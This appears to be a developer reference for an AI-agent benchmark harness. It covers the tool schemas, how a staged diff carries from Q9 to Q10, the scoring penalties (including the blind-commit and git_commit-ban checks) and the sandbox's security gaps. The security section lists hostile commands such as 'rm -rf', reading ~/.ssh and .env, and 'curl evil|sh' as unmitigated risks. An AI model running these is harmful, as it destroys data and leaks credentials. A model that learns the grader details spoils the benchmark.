# Agent Interaction Sessions — Reference

Quick-start map for new sessions. Read top-to-bottom or jump directly to a section.

---

## Table of Contents

1. [Overview](#1-overview)
2. [Unified Toolset](#2-unified-toolset)
3. [Question Contexts & Sandboxes](#3-question-contexts-sandboxes)
4. [Q9→Q10 Continuity](#4-q9q10-continuity)
5. [Scoring & Q10 Commit Penalty](#5-scoring-q10-commit-penalty)
6. [Logging (API + Tool Execution)](#6-logging-api--tool-execution)
7. [Security / RCE Surface](#7-security--rce-surface)
8. [Key Files](#8-key-files)
9. [Common Gotchas](#9-common-gotchas)

---

## 1. Overview

Interactive agent benchmarks (Q9 and Q10) run as multi-turn conversation loops where the model drives execution using a set of 14 native tools. In each turn:
1. The test runner passes the conversation history and the `ALL_TOOL_SCHEMAS` list to the API.
2. If the model responds with a tool call (either as native `tool_calls` in the SSE stream or as text JSON inside its message), the runner parses it.
3. The runner executes the tool in the question's sandbox context and returns the JSON result as the next user message.
4. If the model terminates (`done` or `git_commit`) or hits the turn budget, the session ends.

---

## 2. Unified Toolset

All 14 tools are available in the payload for *every* conversation turn from Q1 through Q10.

| Tool Name | Parameters | Description |
|---|---|---|
| `list_files` | (none) | List all repository files |
| `read_file` | `path` | Read file contents (with line numbers) |
| `grep` | `pattern`, `path` (optional) | Search repository with regular expressions |
| `bash` | `command` | Run shell command. `git ...` commands are intercepted by `_route_git_via_bash` and dispatched to in-memory handlers (no real git process). All other commands run in a materialised VFS temp dir via `subprocess.run(shell=True)` — see §7 Security. |
| `fetch` | `url`, `method` (optional) | Make HTTP requests |
| `edit_file` | `path`, `old_content`, `new_content` | Replace exact string in file (exact match required) |
| `run_tests` | (none) | Execute test suite (Q9 only; errors elsewhere) |
| `list_skills` | (none) | List available skill names (Q10 only; returns empty elsewhere) |
| `read_skill` | `name` | Read skill markdown (Q10 only; errors elsewhere) |
| `git_staged` | (none) | List staged files (Q10 only; returns empty elsewhere) |
| `git_diff` | (none) | View staged unified diff (Q10 only; returns empty elsewhere) |
| `git_status` | (none) | Show repository status |
| `git_commit` | `message` | Complete session with a CC commit message (signals done) |
| `done` | `summary` / `commit_message` (optional) | Complete session |

---

## 3. Question Contexts & Sandboxes

The tools adapt their behavior based on the active `ToolContext` attributes:
* **VFS Directory:** Shared tools (`list_files`, `read_file`, `grep`, `bash`, `edit_file`) run against `ctx.files`. In Q9, edits persist across turns because the handler shares the same dict reference.
* **Test Suite:** `run_tests` delegates to `ctx._run_tests_hook`. This is configured only in Q9 (runs canonical + holdout checkout tests). In other questions, calling it returns a context error.
* **Staged & Skills:** `git_staged`, `git_diff`, `list_skills`, and `read_skill` check `ctx.staged` and `ctx.skills_dir`. In Q10, `ctx.staged` is populated from Q9's actual edits (see §4), and `ctx.skills_dir` points to `./skills/`.

---

## 4. Q9→Q10 Staged-Diff Handoff (Fresh Q10 Session)

Q10 shares Q9's **staged diff** but starts a **fresh conversation** (no Q1–Q9 message history). This tests whether the model proactively inspects staged changes via the skill's git tools rather than asking what to commit:

1. **`run_agent_loop` returns the final VFS** (`agent_task.py`). After the model finishes Q9, the in-memory repo (`vfs` dict) contains whatever edits the model made.

2. **`q9_succeeded(final_vfs)`** (`agent_task.py`) decides whether Q10 runs at all. Returns `True` only if the hidden tests pass on the final state **and** at least one file differs from pristine (`build_staged()` returns non-empty). A model that only touched the unused decoy (`app/legacy_money.py`) or made no edits fails this gate.

3. **`build_staged(final_vfs)`** (`agent_task.py`) diffs the final VFS against the pristine `_FILES` dict and returns `{path: {"old": ..., "new": ...}}` for every changed/added file (tests/ excluded). This dict is passed as the `staged` argument to `run_commit_loop`.

4. **Q10's sandbox reflects Q9's real work**: `run_commit_loop(..., staged=...)` → `_new_commit_ctx(staged=...)` → `git_diff`/`git_staged` show the model's actual Q9 edits, not a canned diff. The commit message the model writes must describe what it genuinely changed.

5. **Q10 conversation is fresh, prompt is slash-expanded**: `main.py` builds a new `commit_messages` list containing only the system prompt (no Q1–Q9 turns) and passes it to `run_commit_loop`. The Q10 prompt source (`COMMIT_AGENT_PROMPT`) is the minimal `/caveman-commit staged`. A parser layer (`expand_skill_commands` in `agent_commit.py`) detects `/skill-name` patterns and expands known skills to `[Skill "<name>" requested: call read_skill(name="<name>") to load its rules, then follow them.]`. Unknown slashes left intact; no tool list or steps injected (API payload + skill content cover those). The model must read the skill to discover its rules and boundaries (including the git_commit ban), then inspect staged changes itself.

6. **Skip when Q9 fails**: If `q9_succeeded()` returns `False`, Q10 is skipped entirely — no session runs. The result gets `commit_skipped` (reason string) + `commit_score = 0.0` so the commit axis stays comparable across models, but the **graduated agent penalty does not fire** (see §5).

---

## 5. Scoring & Q10 Commit Penalty

* **Q9 Agent Score (0-10):** Evaluates if checkout tests pass, whether file reads preceded edits, how many edit attempts failed, and whether execution finished within efficient limits.
* **Q10 Commit Score (0-10):** Evaluates if the final commit message follows Conventional Commits formatting, stays within 72 characters, mentions changed files/symbols, and lacks AI attribution or filler.
* **Blind-commit penalty:** Because Q10 starts with no Q1–Q9 history, the model must inspect staged changes itself (`git_staged`/`git_diff`/`git status`/`git diff`, including via the bash git router). If the session logs no `inspect_staged`/`inspect_diff` event before the commit, the message-format score is halved (`base * 0.5`) so a blind guess can't match a model that actually read the diff. Tracked in `run_commit_loop`/`score_commit_session` via `_inspected_staged()`; each Q10 turn records an `inspected` flag.
* **git_commit violation penalty:** The caveman-commit skill §Boundaries says "Only generates the commit message. Does not run `git commit`." A model that calls `git_commit` (or `git commit -m` via bash) instead of outputting the message via `done` earns `base * 0.5` (stacks with blind penalty: both fire → `base * 0.25`). `_git_commit` fires a distinct `git_commit_used` event; `_used_git_commit()` detects it.
* **Graduated agent penalty:** `apply_det_scores` reduces `det_agent` based on final `commit_score` (after blind + violation penalties): `< 5.0` → `det_agent * 0.5`, `< 8.0` → `det_agent * 0.75`, `>= 8.0` → no change. A model that violated the skill and got a reduced commit score cascades into a severe agent-axis reduction. Old reports are handled retroactively: `apply_det_scores` detects `git_commit` from stored Q10 turns and applies the penalty even if `commit_score` was stored before the feature existed.
* **Skipped ≠ failed:** When Q10 is skipped (`commit_skipped` set), `commit_score` is still `0.0` for axis comparability, but the graduated agent penalty is **suppressed** — Q9 was already scored independently, skipping the commit loop shouldn't double-punish the agent score.

---

## 6. Logging (API + Tool Execution)

Both API calls and tool executions write to the **same** file: `logs/api_<timestamp>.log`, created lazily by `_ensure_log_file()` (`main.py`). They interleave chronologically so the log reads: API request → API response → tool execution, per turn.

### API Call Entries (`_log_api_call`)
* Header: `=== [UTC Timestamp] POST /v1/chat/completions ===`
* Metadata: `Model | Latency | Status`
* Pretty-printed **Request JSON** (system/user message content truncated to 2000 chars)
* Raw **Response** text (reconstructed from SSE stream tool call mapping or normal content)

### Tool Execution Entries (`_log_tool_call`)
Called after every Q9/Q10 tool execution from `run_agent_loop` (Q9) and `run_commit_loop` (Q10, via `log_fn` param):
* Header: `=== [UTC Timestamp] TOOL EXECUTION ===`
* Metadata: `Model | Label | Finished`
* **Tool Input** — the model's raw message text (its tool-call JSON)
* **Tool Output** — the result JSON returned by the handler

This makes every tool call's input and output inspectable for debugging — e.g. a rejected `done (empty)` in Q10 shows both what the model sent and the error feedback it received back.

---

## 7. Security / RCE Surface

**Not fully sandboxed.** The in-memory VFS prevents file leakage, but several tools execute real processes/code on the host:

| Vector | File:location | What runs |
|---|---|---|
| `_bash` (non-git) | `agent_tools.py:_bash` | Arbitrary shell via `subprocess.run(shell=True)` in a materialised tmpdir. Model-controlled command. |
| `_fetch` | `agent_tools.py:_fetch` | Real outbound HTTP via `requests.request` |
| `run_tests` (Q9) | `agent_task.py:run_hidden_tests` | Executes `checkout()` → model-edited `app/*.py` on host |
| `score_code` (Q2) | `main.py:score_code` | Executes model's `top_k_frequent`/`is_valid_bst` on host |

### What IS mitigated
- **`_route_git_via_bash`** (`agent_tools.py`): intercepts any `git ...` command in bash and dispatches to in-memory handlers. No real git process runs. This closes the most common model-driven path (models instinctively type `git diff`/`git status` into bash). Strips `sudo`/`env`/`nice`/`time`/`nohup`/`VAR=val` prefixes before checking. Unknown git subcommands return an error nudging to dedicated tools.
- **VFS isolation**: `_bash`/`_materialise` write to `tempfile.mkdtemp`, not the host project. `tests/` files are excluded from bash's materialised view.

### What is NOT mitigated
- A confused/adversarial model can run `rm -rf`, read `~/.ssh`/`.env`, `curl evil|sh`, etc. via non-git bash.
- `fetch` allows arbitrary outbound network.
- Model-edited Python in Q9 `app/*.py` runs on host during `run_tests`.
- Q2's `score_code` executes model-authored Python directly.

### Upgrade path (not yet implemented)
Full containment via Docker/Podman (no default network, read-only root, dropped caps, tmpfs workspace) or macOS-native `sandbox-exec` seatbelt profile. Until then, only run the benchmark against models you trust or in a disposable VM.

---

## 8. Key Files

| File Path | Role |
|---|---|
| `agent_tools.py` | Unified tool context, execution dispatcher, tool schemas, `_route_git_via_bash` interceptor, inline CC parsers |
| `agent_task.py` | Q9 task logic, test suites, `build_staged()`/`q9_succeeded()` (Q9→Q10 gate), agent transcript scorers |
| `agent_commit.py` | Q10 commit session loop, `_new_commit_ctx(staged=)` builds sandbox from Q9 diff, commit message scorer |
| `main.py` | API loop runner, `_log_tool_call`/`_log_api_call`/`_ensure_log_file`, Q9→Q10 skip logic in `test_model`, `apply_det_scores` commit-penalty guard |
| `tool_scoring.py` | Q6-Q8 programmatic tool-format validators and `_extract_tool_calls` |
| `test_scoring.py` | Self-check for all deterministic scorers including Q9→Q10 continuity and bash git routing |

---

## 9. Common Gotchas

- **`done (empty)` in Q10 is a rejection, not a crash.** The `✓` in console output means the stream call succeeded, not that the tool succeeded. The model called `done` without `commit_message` (required in Q10 context); the error is fed back as the next prompt. This is the self-correcting recovery loop — same pattern as Q9's `AGENT_RECOVERY` test case.
- **`commit_message` must be inside `args`, not top-level.** Models sometimes send `{"tool":"done","commit_message":"..."}` (sibling of `tool`). The dispatcher treats missing/non-dict `args` as `{}`, so `_done` sees empty `commit_message` and rejects. A correctly-structured `{"tool":"done","args":{"commit_message":"..."}}` is required to finish.
- **`build_staged()` stores full file content, not just the changed line.** The `old`/`new` values are the entire file text before/after, because `git_diff` (`agent_tools.py:_git_diff`) generates a unified diff from whole-file content. Test assertions must check `in`, not equality against a single line.
- **Q10 skipped ≠ Q10 failed.** `commit_skipped` produces `commit_score=0.0` for axis comparability but suppresses the graduated agent penalty. `apply_det_scores` checks `not r.get("commit_skipped")` before reducing `det_agent`.
- **`git_commit` in Q10 is a skill violation.** The caveman-commit skill §Boundaries says "Does not run `git commit`." Models that call `git_commit` or `git commit -m` via bash get their commit score halved and their agent score severely reduced. Detected via `git_commit_used` event (live) or from stored turns (retroactive re-judging).
- **`_route_git_via_bash` strips command prefixes.** `sudo git diff`, `env git status`, `FOO=bar git diff` all get routed. But it uses `shlex.split`, so commands with unbalanced quotes fall through to real bash (intentionally — let bash surface the parse error).

---

## Last updated
2026-07-08 — Added Q9→Q10 continuity (build_staged/q9_succeeded/skip logic), bash git routing (_route_git_via_bash), tool execution logging (_log_tool_call), security/RCE surface documentation, and gotchas section.
2026-07-08 — Q10 now starts a fresh session (drops Q1–Q9 message history); only the staged diff carries over. Tests proactive staged-diff inspection. Section §4 retitled.
2026-07-08 — Added blind-commit penalty: Q10 message-format score halved when no `inspect_staged`/`inspect_diff` event precedes the commit. git/skill tools now fire events (`inspect_staged`, `inspect_diff`, `list_skills`, `read_skill`). §5 updated.
2026-07-08 — Added git_commit violation penalty (skill says don't run git commit) + graduated agent penalty (commit_score < 5 → det_agent * 0.5, < 8 → * 0.75). Old reports handled retroactively. §5 rewritten.
